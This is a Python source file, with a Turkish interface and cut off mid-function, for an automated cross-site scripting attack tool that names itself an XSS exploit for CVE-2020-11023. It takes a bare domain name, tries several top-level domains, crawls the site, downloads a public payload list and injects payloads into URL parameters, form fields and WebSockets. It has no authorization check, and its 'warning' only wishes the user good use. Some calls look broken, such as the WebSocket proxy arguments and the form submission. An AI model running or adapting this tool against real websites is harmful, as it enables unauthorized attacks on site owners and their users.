import argparse
import requests
import asyncio
import aiohttp
from playwright.async_api import async_playwright, TimeoutError as PlaywrightTimeoutError
from rich.console import Console
from rich.table import Table
from rich.prompt import Prompt, IntPrompt
from rich.panel import Panel
from rich.box import HEAVY
from rich.markup import escape
import urllib.parse
import sys
import json
import csv
import re
import websockets
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta
import os
import logging

# Türkçe konsol arayüzü için
console = Console()

# Bağımlılık kontrolü
def check_dependencies():
    required = ['rich', 'requests', 'aiohttp', 'websockets', 'playwright']
    for module in required:
        try:
            __import__(module)
        except ImportError:
            console.print(f"[bold red]Hata: {module} kütüphanesi eksik. Lütfen yükleyin: pip install {module}[/bold red]")
            sys.exit(1)

# Şık banner fonksiyonu
def print_banner():
    banner = """
  ███████╗███████╗██████╗  ██████╗ ██████╗ ██████╗ ███████╗██████╗ 
  ██╔════╝██╔════╝██╔══██╗██╔═══██╗██╔══██╗██╔══██╗██╔════╝██╔══██╗
  ███████╗█████╗  ██████╔╝██║   ██║██║  ██║██████╔╝█████╗  ██████╔╝
  ╚════██║██╔══╝  ██╔═══╝ ██║   ██║██║  ██║██╔═══╝ ██╔══╝  ██╔══██╗
  ███████║███████╗██║     ╚██████╔╝██████╔╝██║     ███████╗██║  ██║
  ╚══════╝╚══════╝╚═╝      ╚═════╝ ╚═════╝ ╚═╝     ╚══════╝╚═╝  ╚═╝
"""
    try:
        console.print(Panel(
            f"[bold green]{banner}[/bold green]\n[bold white]CVE-2020-11023 | jQuery < 3.5.0 DOM-based XSS bug[/bold white]\n[bold cyan]Coded by z3r0 & gassal[/bold cyan]",
            title="[bold cyan]XSS EXPLOİT[/bold cyan]",
            border_style="green",
            box=HEAVY,
            expand=False,
            padding=(1, 2)
        ))
    except Exception as e:
        console.print("[bold yellow]Uyarı: Banner gösterilemedi, basit mod kullanılıyor.[/bold yellow]")
        print("XSS Tester\nCVE-2020-11023 | jQuery < 3.5.0 DOM-based XSS bug\nCoded by z3r0 & gassal")

# Yasal uyarı
def show_warning():
    console.print("[bold red]UYARI:[/bold red] İYİ KULLANIMLAR DİLERİZ..")
    console.print("[bold yellow]İnstagram@zerodefacer[/bold yellow]")
    if Prompt.ask("[green]Devam etmek istiyor musunuz? [e/h][/green]", choices=["e", "h"], default="e") == "h":
        console.print("[bold red]Çıkış yapılıyor...[/bold red]")
        sys.exit()

# URL doğrulama
def validate_url(url, proxy=None):
    if not url.startswith(("http://", "https://")):
        console.print(f"[bold red]Hata: Geçersiz URL formatı: {url}. http:// veya https:// ile başlamalı.[/bold red]")
        return False
    try:
        proxies = {"http": proxy, "https": proxy} if proxy else None
        response = requests.head(url, timeout=5, allow_redirects=True, proxies=proxies)
        if response.status_code >= 400:
            console.print(f"[bold yellow]Uyarı: {url} erişilemiyor (Durum Kodu: {response.status_code}).[/bold yellow]")
            return False
        return True
    except requests.RequestException as e:
        console.print(f"[bold yellow]Uyarı: {url} erişilemiyor: {e}[/bold yellow]")
        return False

# WebSocket URL doğrulama
async def validate_websocket_url(url, proxy=None):
    try:
        extra_args = {'extra_args': {'--proxy-server': proxy}} if proxy else {}
        async with websockets.connect(url, timeout=3, **extra_args) as websocket:
            return True
    except Exception:
        return False

# Özelleştirilmiş ArgumentParser sınıfı
class CustomArgumentParser(argparse.ArgumentParser):
    def error(self, message):
        if "required: -u/--url" in message:
            console.print("[bold red]Hata: [green]-u/--url[/green] parametresi zorunludur.[/bold red]")
            console.print("[bold yellow]Örnek Kullanım:[/bold yellow]")
            console.print("  python xss_tester.py -u testsite -l com,org")
            console.print("  python xss_tester.py -u example -l com -t 10 --timeout 10000 --payload-filter script --proxy http://proxy:8080")
            console.print("[bold yellow]Yardım için: python xss_tester.py --help[/bold yellow]")
        else:
            console.print(f"[bold red]Hata: {message}[/bold red]")
        self.print_help()
        sys.exit(2)

    def print_help(self):
        console.print("[bold cyan]XSS Tester: Stored ve Reflected XSS açıklarını test eder.[/bold cyan]")
        console.print("[bold yellow]Kullanım: python xss_tester.py [seçenekler][/bold yellow]\n")
        table = Table(box=HEAVY, style="green")
        table.add_column("[bold green]Seçenek[/bold green]", style="green")
        table.add_column("[bold green]Uzun Biçim[/bold green]", style="green")
        table.add_column("[bold cyan]Açıklama[/bold cyan]", style="cyan")
        options = [
            ("-u", "--url", "Test edilecek ana domain (uzantısız, örn: testsite) [Zorunlu]"),
            ("-l", "--extensions", "Test edilecek domain uzantıları (örn: com,org veya tümü)"),
            ("--headers", "--headers", "Ek HTTP başlıkları (örn: User-Agent:test,X-Test:value)"),
            ("-t", "--threads", "Thread sayısı (varsayılan: 5)"),
            ("-v", "--verbose", "Ayrıntı seviyesi (0: minimum, 1: normal, 2: ayrıntılı)"),
            ("-d", "--payload-filter", "Payload filtresi (örn: script, img, svg, all)"),
            ("-p", "--max-payloads", "Maksimum payload sayısı (0 = tümü)"),
            ("--params", "--params", "Ek URL parametreleri (örn: q=test,id=123)"),
            ("--data", "--data", "POST istekleri için veri (örn: username=test)"),
            ("--json", "--json", "JSON formatında çıktı"),
            ("--cookie", "--cookie", "Test için çerezler (örn: session=abc123)"),
            ("--timeout", "--timeout", "Test zaman aşımı (ms, varsayılan: 5000)"),
            ("--level", "--level", "Tarama seviyesi (1: hafif, 2: orta, 3: derin)"),
            ("--skip-dom", "--skip-dom", "DOM tabanlı XSS testlerini atla"),
            ("--skip-reflect", "--skip-reflect", "Reflected XSS testlerini atla"),
            ("--crawl", "--crawl", "Web tarayıcısını çalıştır"),
            ("--seeds", "--seeds", "Tarama için başlangıç URL'leri (virgülle ayrılmış)"),
            ("--path", "--path", "Test için belirli bir yol (örn: /comments)"),
            ("--log", "--log", "Log dosyasının yolu"),
            ("--output", "--output", "Çıktı dosyasının yolu (örn: results.csv)"),
            ("--update", "--update", "Payload ve CVE listesini güncelle"),
            ("--cve-api-key", "--cve-api-key", "CVE verileri için API anahtarı (örn: NIST NVD API key)"),
            ("--proxy", "--proxy", "Proxy sunucusu (örn: http://proxy:8080)")
        ]
        for short, long, desc in options:
            table.add_row(f"[green]{short}[/green]", f"[green]{long}[/green]", f"[cyan]{desc}[/cyan]")
        console.print(table)

# Komut satırı parametrelerini ayrıştırma
def parse_arguments():
    parser = CustomArgumentParser(description="XSS Tester: Stored ve Reflected XSS açıklarını test eder.")
    parser.add_argument("-u", "--url", type=str, required=True, help="[cyan]Test edilecek ana domain (uzantısız, örn: testsite)[/cyan]")
    parser.add_argument("-l", "--extensions", type=str, default="tümü", help="[cyan]Test edilecek domain uzantıları (örn: com,org veya tümü)[/cyan]")
    parser.add_argument("--headers", type=str, default="", help="[cyan]Ek HTTP başlıkları (örn: User-Agent:test,X-Test:value)[/cyan]")
    parser.add_argument("-t", "--threads", type=int, default=5, help="[cyan]Thread sayısı (varsayılan: 5)[/cyan]")
    parser.add_argument("-v", "--verbose", type=int, default=1, choices=[0, 1, 2], help="[cyan]Ayrıntı seviyesi (0: minimum, 1: normal, 2: ayrıntılı)[/cyan]")
    parser.add_argument("-d", "--payload-filter", type=str, default="all", help="[cyan]Payload filtresi (örn: script, img, svg, all)[/cyan]")
    parser.add_argument("-p", "--max-payloads", type=int, default=1000, help="[cyan]Maksimum payload sayısı (0 = tümü)[/cyan]")
    parser.add_argument("--params", type=str, default="", help="[cyan]Ek URL parametreleri (örn: q=test,id=123)[/cyan]")
    parser.add_argument("--data", type=str, default="", help="[cyan]POST istekleri için veri (örn: username=test)[/cyan]")
    parser.add_argument("--json", action="store_true", help="[cyan]JSON formatında çıktı[/cyan]")
    parser.add_argument("--cookie", type=str, default="", help="[cyan]Test için çerezler (örn: session=abc123)[/cyan]")
    parser.add_argument("--timeout", type=int, default=5000, help="[cyan]Test zaman aşımı (ms, varsayılan: 5000)[/cyan]")
    parser.add_argument("--level", type=int, default=2, choices=[1, 2, 3], help="[cyan]Tarama seviyesi (1: hafif, 2: orta, 3: derin)[/cyan]")
    parser.add_argument("--skip-dom", action="store_true", help="[cyan]DOM tabanlı XSS testlerini atla[/cyan]")
    parser.add_argument("--skip-reflect", action="store_true", help="[cyan]Reflected XSS testlerini atla[/cyan]")
    parser.add_argument("--crawl", action="store_true", help="[cyan]Web tarayıcısını çalıştır[/cyan]")
    parser.add_argument("--seeds", type=str, default="", help="[cyan]Tarama için başlangıç URL'leri (virgülle ayrılmış)[/cyan]")
    parser.add_argument("--path", type=str, default="", help="[cyan]Test için belirli bir yol (örn: /comments)[/cyan]")
    parser.add_argument("--log", type=str, default="xss.log", help="[cyan]Log dosyasının yolu[/cyan]")
    parser.add_argument("--output", type=str, default="", help="[cyan]Çıktı dosyasının yolu (örn: results.csv)[/cyan]")
    parser.add_argument("--update", action="store_true", help="[cyan]Payload ve CVE listesini güncelle[/cyan]")
    parser.add_argument("--cve-api-key", type=str, default="", help="[cyan]CVE verileri için API anahtarı (örn: NIST NVD API key)[/cyan]")
    parser.add_argument("--proxy", type=str, default="", help="[cyan]Proxy sunucusu (örn: http://proxy:8080)[/cyan]")
    return parser.parse_args()

# Şık parametre menüsü
def get_user_parameters(args):
    console.print(Panel(
        "[blue]Test Parametreleri\nLütfen test edilecek domaini ve diğer parametreleri dikkatlice girin.[/blue]",
        title="[bold blue]XSS Tester Menü[/bold blue]",
        border_style="blue",
        box=HEAVY,
        expand=False
    ))

    base_domain = args.url
    if not base_domain:
        console.print(Panel(
            "[blue]Test edilecek ana domain (uzantısız)\nÖrnek: testsite\nZorunlu: Geçerli bir domain girin[/blue]",
            title="[bold blue]Ana Domain Girişi[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        while True:
            base_domain = Prompt.ask("[green]Ana domain (uzantısız)[/green]")
            if base_domain:
                break
            console.print("[bold red]Hata: Domain zorunludur.[/bold red]")
    
    available_extensions = [".com", ".org", ".net", ".io"]
    extensions = args.extensions
    if not extensions:
        console.print(Panel(
            "[blue]Test edilecek domain uzantıları\nÖrnek: com,org,net veya tümü\nVarsayılan: tümü[/blue]",
            title="[bold blue]Domain Uzantıları[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        extensions = Prompt.ask("[green]Domain uzantıları (virgülle ayırın veya 'tümü' yazın)[/green]", default="tümü")
    
    if extensions.lower() == "tümü":
        extensions = available_extensions
    else:
        extensions = [ext.strip() for ext in extensions.split(",") if ext.strip()]
        extensions = [ext if ext.startswith(".") else f".{ext}" for ext in extensions]
        extensions = [ext for ext in extensions if ext in available_extensions]
        if not extensions:
            extensions = available_extensions
            console.print("[bold yellow]Uyarı: Geçersiz uzantılar, tümü kullanılacak.[/bold yellow]")
    
    proxy = args.proxy
    if not proxy:
        console.print(Panel(
            "[blue]Proxy sunucusu\nÖrnek: http://proxy:8080\nVarsayılan: Yok[/blue]",
            title="[bold blue]Proxy Ayarları[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        proxy = Prompt.ask("[green]Proxy sunucusu (örn: http://proxy:8080)[/green]", default="")
    
    base_urls = []
    for ext in extensions:
        url = f"https://{base_domain}{ext}"
        if validate_url(url, proxy):
            base_urls.append(url)
        else:
            console.print(f"[bold yellow]Uyarı: {url} erişilemiyor, atlanıyor.[/bold yellow]")
    
    if not base_urls:
        console.print("[bold red]Hata: Hiçbir domain erişilebilir değil. Lütfen geçerli bir domain girin. Çıkış yapılıyor.[/bold red]")
        sys.exit(1)

    max_concurrent = args.threads
    if not max_concurrent:
        console.print(Panel(
            "[blue]Maksimum eşzamanlı test sayısı\nÖrnek: 10-20\nVarsayılan: 10[/blue]",
            title="[bold blue]Eşzamanlı Test Sayısı[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        max_concurrent = IntPrompt.ask("[green]Eşzamanlı test sayısı[/green]", default=10, show_default=True)
    if max_concurrent < 1:
        max_concurrent = 10
        console.print("[bold yellow]Uyarı: Geçersiz sayı, varsayılan değer (10) kullanılıyor.[/bold yellow]")
    
    timeout = args.timeout
    if not timeout:
        console.print(Panel(
            "[blue]Test zaman aşımı (milisaniye)\nÖrnek: 5000\nVarsayılan: 5000[/blue]",
            title="[bold blue]Zaman Aşımı[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        timeout = IntPrompt.ask("[green]Zaman aşımı (ms)[/green]", default=5000, show_default=True)
    if timeout < 1000:
        timeout = 5000
        console.print("[bold yellow]Uyarı: Geçersiz zaman aşımı, varsayılan değer (5000) kullanılıyor.[/bold yellow]")
    
    payload_filter = args.payload_filter
    if not payload_filter:
        console.print(Panel(
            "[blue]Payload filtresi\nÖrnek: 'script', 'img', 'svg', 'all'\nVarsayılan: all[/blue]",
            title="[bold blue]Payload Filtresi[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        payload_filter = Prompt.ask("[green]Payload filtresi[/green]", default="all")
    if payload_filter.lower() not in ["script", "img", "svg", "all"]:
        payload_filter = "all"
        console.print("[bold yellow]Uyarı: Geçersiz filtre, tüm payload'lar test edilecek.[/bold yellow]")
    
    max_payloads = args.max_payloads
    if not max_payloads:
        console.print(Panel(
            "[blue]Test edilecek maksimum payload sayısı\n0 = tümü\nVarsayılan: 1000[/blue]",
            title="[bold blue]Maksimum Payload Sayısı[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        max_payloads = IntPrompt.ask("[green]Maksimum payload sayısı[/green]", default=1000, show_default=True)
    if max_payloads < 0:
        max_payloads = 0
        console.print("[bold yellow]Uyarı: Geçersiz sayı, tüm payload'lar test edilecek.[/bold yellow]")
    
    output_format = "json" if args.json else args.output or "table"
    if not args.json and not args.output:
        console.print(Panel(
            "[blue]Çıktı formatı\nSeçenekler: table, json, csv\nVarsayılan: table[/blue]",
            title="[bold blue]Çıktı Formatı[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        output_format = Prompt.ask("[green]Çıktı formatı[/green]", default="table", choices=["table", "json", "csv"])
    
    track_url = args.path
    if not track_url:
        console.print(Panel(
            f"[blue]Stored XSS için takip edilecek URL\nÖrnek: https://{base_domain}.com/comments\nVarsayılan: İlk erişilebilir URL ({base_urls[0]})[/blue]",
            title="[bold blue]Takip URL'si[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        track_url = Prompt.ask("[green]Takip URL'si[/green]", default=base_urls[0])
    while not validate_url(track_url, proxy):
        console.print(f"[bold red]Hata: Geçersiz takip URL'si: {track_url}. Lütfen geçerli bir URL girin.[/bold red]")
        console.print(f"[bold yellow]Örnek: https://{base_domain}.com/comments veya {base_urls[0]}[/bold yellow]")
        track_url = Prompt.ask("[green]Takip URL'si[/green]", default=base_urls[0])
    
    test_websocket = args.seeds and "ws" in args.seeds
    if not test_websocket:
        console.print(Panel(
            "[blue]WebSocket testi yapılsın mı?\nSeçenekler: e (evet), h (hayır)\nVarsayılan: h[/blue]",
            title="[bold blue]WebSocket Testi[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        test_websocket = Prompt.ask("[green]WebSocket testi[/green]", choices=["e", "h"], default="h") == "e"
    
    headers = args.headers
    if not headers:
        console.print(Panel(
            "[blue]Ek HTTP başlıkları\nÖrnek: User-Agent:test,X-Test:value\nVarsayılan: Yok[/blue]",
            title="[bold blue]HTTP Başlıkları[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        headers = Prompt.ask("[green]HTTP başlıkları (virgülle ayırın)[/green]", default="")
    headers_dict = {k.strip(): v.strip() for k, v in [h.split(":") for h in headers.split(",") if ":" in h]}
    
    cookies = args.cookie
    if not cookies:
        console.print(Panel(
            "[blue]Test için çerezler\nÖrnek: session=abc123\nVarsayılan: Yok[/blue]",
            title="[bold blue]Çerezler[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        cookies = Prompt.ask("[green]Çerezler (virgülle ayırın)[/green]", default="")
    cookies_dict = {k.strip(): v.strip() for k, v in [c.split("=") for c in cookies.split(",") if "=" in c]}
    
    params = args.params
    if not params:
        console.print(Panel(
            "[blue]Ek URL parametreleri\nÖrnek: q=test,id=123\nVarsayılan: Yok[/blue]",
            title="[bold blue]URL Parametreleri[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        params = Prompt.ask("[green]URL parametreleri (virgülle ayırın)[/green]", default="")
    params_dict = {k.strip(): v.strip() for k, v in [p.split("=") for p in params.split(",") if "=" in p]}
    
    data = args.data
    if not data:
        console.print(Panel(
            "[blue]POST istekleri için veri\nÖrnek: username=test,password=123\nVarsayılan: Yok[/blue]",
            title="[bold blue]POST Verisi[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        data = Prompt.ask("[green]POST verisi (virgülle ayırın)[/green]", default="")
    data_dict = {k.strip(): v.strip() for k, v in [d.split("=") for d in data.split(",") if "=" in d]}
    
    level = args.level
    if not args.level:
        console.print(Panel(
            "[blue]Tarama seviyesi\n1: Hafif (sadece formlar), 2: Orta (formlar + parametreler), 3: Derin (tam tarama)\nVarsayılan: 2[/blue]",
            title="[bold blue]Tarama Seviyesi[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        level = IntPrompt.ask("[green]Tarama seviyesi[/green]", default=2, choices=["1", "2", "3"])
    
    seeds = args.seeds.split(",") if args.seeds else []
    if not seeds and args.crawl:
        console.print(Panel(
            f"[blue]Tarama için başlangıç URL'leri\nÖrnek: https://{base_domain}.com/page1,https://{base_domain}.com/page2\nVarsayılan: Yok[/blue]",
            title="[bold blue]Başlangıç URL'leri[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        seeds = Prompt.ask("[green]Başlangıç URL'leri (virgülle ayırın)[/green]", default="").split(",")
    seeds = [s.strip() for s in seeds if s.strip() and validate_url(s.strip(), proxy)]
    
    cve_api_key = args.cve_api_key
    if not cve_api_key:
        console.print(Panel(
            "[blue]CVE verileri için API anahtarı (örn: NIST NVD API key)\nBoş bırakılırsa varsayılan erişim kullanılır\nVarsayılan: Yok[/blue]",
            title="[bold blue]CVE API Anahtarı[/bold blue]",
            border_style="blue",
            box=HEAVY,
            expand=False
        ))
        cve_api_key = Prompt.ask("[green]CVE API anahtarı[/green]", default="")
    
    log_file = args.log
    output_file = args.output
    crawl = args.crawl
    skip_dom = args.skip_dom
    skip_reflect = args.skip_reflect
    update = args.update
    verbose = args.verbose
    
    return {
        "base_urls": base_urls,
        "max_concurrent": max_concurrent,
        "timeout": timeout,
        "payload_filter": payload_filter.lower(),
        "max_payloads": max_payloads,
        "output_format": output_format.lower(),
        "track_url": track_url,
        "test_websocket": test_websocket,
        "headers": headers_dict,
        "cookies": cookies_dict,
        "params": params_dict,
        "data": data_dict,
        "level": level,
        "seeds": seeds,
        "crawl": crawl,
        "skip_dom": skip_dom,
        "skip_reflect": skip_reflect,
        "log_file": log_file,
        "output_file": output_file,
        "update": update,
        "verbose": verbose,
        "cve_api_key": cve_api_key,
        "proxy": proxy
    }

# CVE'leri çekme (NIST NVD API)
async def fetch_cves(cve_api_key, proxy=None, retries=3):
    cve_url = "https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=xss&resultsPerPage=50"
    headers = {"apiKey": cve_api_key} if cve_api_key else {}
    cves = []
    for attempt in range(retries):
        async with aiohttp.ClientSession(headers=headers) as session:
            try:
                async with session.get(cve_url, timeout=10, proxy=proxy) as response:
                    if response.status == 429:
                        console.print(f"[bold yellow]Uyarı: Rate limit aşıldı, {2 ** attempt} saniye sonra tekrar deneniyor...[/bold yellow]")
                        await asyncio.sleep(2 ** attempt)
                        continue
                    if response.status != 200:
                        console.print(f"[bold red]Hata: CVE'ler çekilemedi (Durum Kodu: {response.status}).[/bold red]")
                        if response.status == 403 and cve_api_key:
                            console.print("[bold yellow]Uyarı: Sağlanan CVE API anahtarı geçersiz veya rate limit aşıldı.[/bold yellow]")
                        return []
                    data = await response.json()
                    for item in data.get("vulnerabilities", []):
                        cve_id = item["cve"]["id"]
                        description = item["cve"]["descriptions"][0]["value"]
                        if "XSS" in description or "cross-site scripting" in description.lower():
                            cves.append({"id": cve_id, "description": description})
                    return cves
            except Exception as e:
                console.print(f"[bold red]Hata: CVE'ler çekilemedi: {e}[/bold red]")
    console.print("[bold red]Hata: CVE'ler çekilemedi, tüm denemeler başarısız.[/bold red]")
    return cves

# Exploit'leri çekme (Exploit-DB simülasyonu)
async def fetch_exploit(cve_id, proxy=None):
    exploit_db_url = f"https://www.exploit-db.com/search?cve={cve_id}"
    async with aiohttp.ClientSession() as session:
        try:
            async with session.get(exploit_db_url, timeout=5, proxy=proxy) as response:
                if response.status != 200:
                    return None
                exploit_text = f"Exploit for {cve_id}: Sample XSS exploit code\n" \
                              f"Description: This is a placeholder exploit for {cve_id}\n" \
                              f"Source: Exploit-DB"
                os.makedirs("exploits", exist_ok=True)
                with open(f"exploits/{cve_id}.txt", "w", encoding="utf-8") as f:
                    f.write(exploit_text)
                console.print(f"[bold green]Exploit bulundu ve kaydedildi: exploits/{cve_id}.txt[/bold green]")
                return exploit_text
        except Exception:
            return None

# GitHub'dan XSS payload'larını çekme
def fetch_xss_payloads(payload_filter, max_payloads, threads, proxy=None):
    base_url = "https://raw.githubusercontent.com/payloadbox/xss-payload-list/master/"
    files = [
        "Intruder/xss-payload-list.txt"
    ]
    cleaned_payloads = []
    
    with ThreadPoolExecutor(max_workers=threads) as executor:
        proxies = {"http": proxy, "https": proxy} if proxy else None
        futures = [executor.submit(requests.get, base_url + file_path, timeout=10, proxies=proxies) for file_path in files]
        for future in futures:
            try:
                response = future.result()
                response.raise_for_status()
                content = response.text
                payloads = content.splitlines()
                for payload in payloads:
                    payload = payload.strip()
                    if payload and not payload.startswith(("#", "<!--")):
                        if payload_filter == "all" or \
                           (payload_filter == "script" and "<script" in payload.lower()) or \
                           (payload_filter == "img" and "<img" in payload.lower()) or \
                           (payload_filter == "svg" and "<svg" in payload.lower()):
                            cleaned_payloads.append(escape(payload))
            except requests.RequestException as e:
                console.print(f"[bold red]Hata: Payload'lar indirilemedi: {e}[/bold red]")
    
    if not cleaned_payloads:
        console.print("[bold red]Hata: Hiç payload bulunamadı.[/bold red]")
        return []
    
    if max_payloads > 0:
        cleaned_payloads = cleaned_payloads[:max_payloads]
    
    return cleaned_payloads

# Web tarayıcı (crawler)
async def crawl_urls(page, base_urls, seeds, level):
    crawled_urls = set(base_urls)
    if not seeds:
        return list(crawled_urls)
    
    for seed in seeds:
        try:
            await page.goto(seed, timeout=5000)
            await page.wait_for_load_state("networkidle")
            links = await page.query_selector_all("a[href]")
            for link in links:
                href = await link.get_attribute("href")
                if href:
                    full_url = urllib.parse.urljoin(seed, href)
                    parsed = urllib.parse.urlparse(full_url)
                    if parsed.netloc in [urllib.parse.urlparse(url).netloc for url in base_urls]:
                        if level >= 2:  # Orta ve derin tarama için
                            crawled_urls.add(full_url)
                        elif level == 1 and parsed.path == "":  # Hafif tarama için sadece ana sayfalar
                            crawled_urls.add(full_url)
        except Exception as e:
            console.print(f"[bold yellow]Tarama hatası ({seed}): {e}[/bold yellow]")
    
    return list(crawled_urls)

# Formları ve parametreleri tespit etme
async def detect_forms_and_parameters(page, url, level, params_dict):
    try:
        console.print(f"[bold yellow]Sayfa yükleniyor: {url}...[/bold yellow]")
        await page.goto(url, timeout=5000)
        await page.wait_for_load_state("networkidle")
        console.print(f"[bold green]Sayfa yüklendi: {url}[/bold green]")
        
        forms = []
        params = []
        
        if level >= 1:  # Hafif tarama: sadece formlar
            form_elements = await page.query_selector_all("form")
            console.print(f"[bold yellow]{len(form_elements)} form tespit edildi ({url}).[/bold yellow]")
            for form in form_elements:
                action = await form.get_attribute("action") or url
                method = await form.get_attribute("method") or "get"
                inputs = await form.query_selector_all("input[name]")
                input_list = [(await input.get_attribute("name"), await input.get_attribute("type") or "text") for input in inputs]
                forms.append({"action": action, "method": method.lower(), "inputs": input_list})
        
        if level >= 2:  # Orta ve derin tarama: parametreler
            parsed_url = urllib.parse.urlparse(url)
            query_params = urllib.parse.parse_qs(parsed_url.query)
            params = list(query_params.keys()) + list(params_dict.keys())
            console.print(f"[bold yellow]{len(params)} parametre tespit edildi ({url}): {params}[/bold yellow]")
        
        if not forms and not params:
            console.print(f"[bold yellow]Uyarı: {url} üzerinde form veya parametre bulunamadı. Testler sınırlı olacak.[/bold yellow]")
        
        return forms, params
    except Exception as e:
        console.print(f"[bold red]Form ve parametre tespiti başarısız ({url}): {e}[/bold red]")
        return [], []

# WebSocket testi
async def test_websocket(url, payload, proxy=None):
    if not await validate_websocket_url(url, proxy):
        console.print(f"[bold yellow]Uyarı: Geçersiz WebSocket URL'si: {url}[/bold yellow]")
        return False, None
    try:
        extra_args = {'extra_args': {'--proxy-server': proxy}} if proxy else {}
        async with websockets.connect(url, timeout=3, **extra_args) as websocket:
            await websocket.send(payload)
            response = await websocket.recv()
            if payload in response:
                return True, response
            return False, response
    except Exception:
        return False, None

# XSS testi (Stored ve Reflected)
async def test_xss_payload(page, base_url, track_url, payload, index, timeout, forms, params, test_websocket, cves, headers, cookies, data_dict, skip_dom, skip_reflect, verbose, proxy=None):
    original_payload = payload.replace(r"\[", "[").replace(r"\]", "]")
    encoded_payload = urllib.parse.quote(original_payload)
    results = []
    cve_id = None
    for cve in cves:
        if "XSS" in cve["description"] and any(keyword in original_payload.lower() for keyword in ["script", "img", "svg"]):
            cve_id = cve["id"]
            break

    # Reflected XSS testi
    if not skip_reflect:
        for param in params:
            test_url = f"{base_url}?{param}={encoded_payload}"
            try:
                await page.goto(test_url, timeout=timeout, extra_http_headers=headers)
                await page.wait_for_load_state("networkidle")
                content = await page.content()
                if original_payload in content:
                    console.print(f"[bold green][+] Reflected XSS Payload {index + 1}: {payload} ÇALIŞTI! (URL: {test_url})[/bold green]")
                    if cve_id:
                        await fetch_exploit(cve_id, proxy)
                    results.append((True, payload, test_url, "Reflected", cve_id or "N/A"))
                else:
                    if verbose >= 2:
                        console.print(f"[bold yellow][-] Reflected XSS Payload {index + 1}: {payload} çalışmadı (URL: {test_url})[/bold yellow]")
                    results.append((False, payload, test_url, "Reflected", cve_id or "N/A"))
            except PlaywrightTimeoutError:
                if verbose >= 2:
                    console.print(f"[bold yellow][-] Reflected XSS Payload {index + 1}: Zaman aşımı (URL: {test_url})[/bold yellow]")
                results.append((False, payload, test_url, "Reflected", cve_id or "N/A"))

    # Stored XSS testi
    if not skip_dom:
        for form in forms:
            action = form["action"]
            if not action.startswith(("http://", "https://")):
                action = urllib.parse.urljoin(base_url, action)
            method = form["method"]
            inputs = form["inputs"]
            
            try:
                await page.goto(base_url, timeout=timeout, extra_http_headers=headers)
                await page.wait_for_load_state("networkidle")
                for name, _ in inputs:
                    await page.fill(f"input[name='{name}']", original_payload)
                if method == "post":
                    await page.evaluate("document.forms[0].submit()", data=data_dict)
                else:
                    await page.get_by_role("button", name="submit").click()
                
                await page.goto(track_url, timeout=timeout, extra_http_headers=headers)
                await page.wait_for_load_state("networkidle")
                content = await page.content()
                if original_payload in content:
                    console.print(f"[bold green][+] Stored XSS Payload {index + 1}: {payload} ÇALIŞTI! (URL: {track_url})[/bold green]")
                    if cve_id:
                        await fetch_exploit(cve_id, proxy)
                    results.append((True, payload, track_url, "Stored", cve_id or "N/A"))
                else:
                    if verbose >= 2:
                        console.print(f"[bold yellow][-] Stored XSS Payload {index + 1}: {payload} çalışmadı (URL: {track_url})[/bold yellow]")
                    results.append((False, payload, track_url, "Stored", cve_id or "N/A"))
            except Exception as e:
                if verbose >= 1:
                    console.print(f"[bold yellow][-] Payload {index + 1} testi başarısız ({base_url}): {e}[/bold yellow]")
                results.append((False, payload, track_url, "Stored", cve_id or "N/A"))

    # WebSocket testi
    if test_websocket:
        ws_url = base_url.replace("http", "ws").replace("https", "wss")
        ws_success, ws_response = await test_websocket(ws_url, original_payload, proxy)
        if ws_success:
            console.print(f"[bold green][+] WebSocket XSS Payload {index + 1}: {payload} ÇALIŞTI! (WebSocket: {ws_url})[/bold green]")
            if cve_id:
                await fetch_exploit(cve_id, proxy)
            results.append((True, payload, ws_url, "WebSocket", cve_id or "N/A"))
        else:
            if verbose >= 2:
                console.print(f"[bold yellow][-] WebSocket XSS Payload {index + 1}: {payload} çalışmadı (WebSocket: {ws_url})[/bold yellow]")
            results.append((False, payload, ws_url, "WebSocket", cve_id or "N/A"))

    return results

# Sonuçları kaydetme
def save_results(results, output_format, output_file):
    if not output_file:
        output_file = f"xss_results.{output_format}"
    
    if output_format == "json":
        result_data = [{"id": i + 1, "payload": payload, "url": url, "type": xss_type, "status": "Çalıştı (200 OK)" if success else "Çalışmadı", "cve": cve_id} for i, (success, payload, url, xss_type, cve_id) in enumerate(results)]
        with open(output_file, "w", encoding="utf-8") as f:
            json.dump(result_data, f, ensure_ascii=False, indent=4)
        console.print(f"[bold green]Sonuçlar {output_file} dosyasına kaydedildi.[/bold green]")
    elif output_format == "csv":
        with open(output_file, "w", encoding="utf-8", newline="") as f:
            writer = csv.writer(f)
            writer.writerow(["Payload No", "Payload", "URL", "Tür", "Durum", "CVE"])
            for i, (success, payload, url, xss_type, cve_id) in enumerate(results):
                writer.writerow([i + 1, payload, url, xss_type, "Çalıştı (200 OK)" if success else "Çalışmadı", cve_id])
        console.print(f"[bold green]Sonuçlar {output_file} dosyasına kaydedildi.[/bold green]")

# Ana test fonksiyonu
async def run_xss_tests(base_urls, track_url, payloads, max_concurrent, timeout, output_format, test_websocket, cves, headers, cookies, params_dict, data_dict, level, seeds, crawl, skip_dom, skip_reflect, log_file, output_file, verbose, proxy):
    logging.basicConfig(filename=log_file, level=logging.DEBUG if verbose >= 2 else logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")
    results = []
    async with async_playwright() as p:
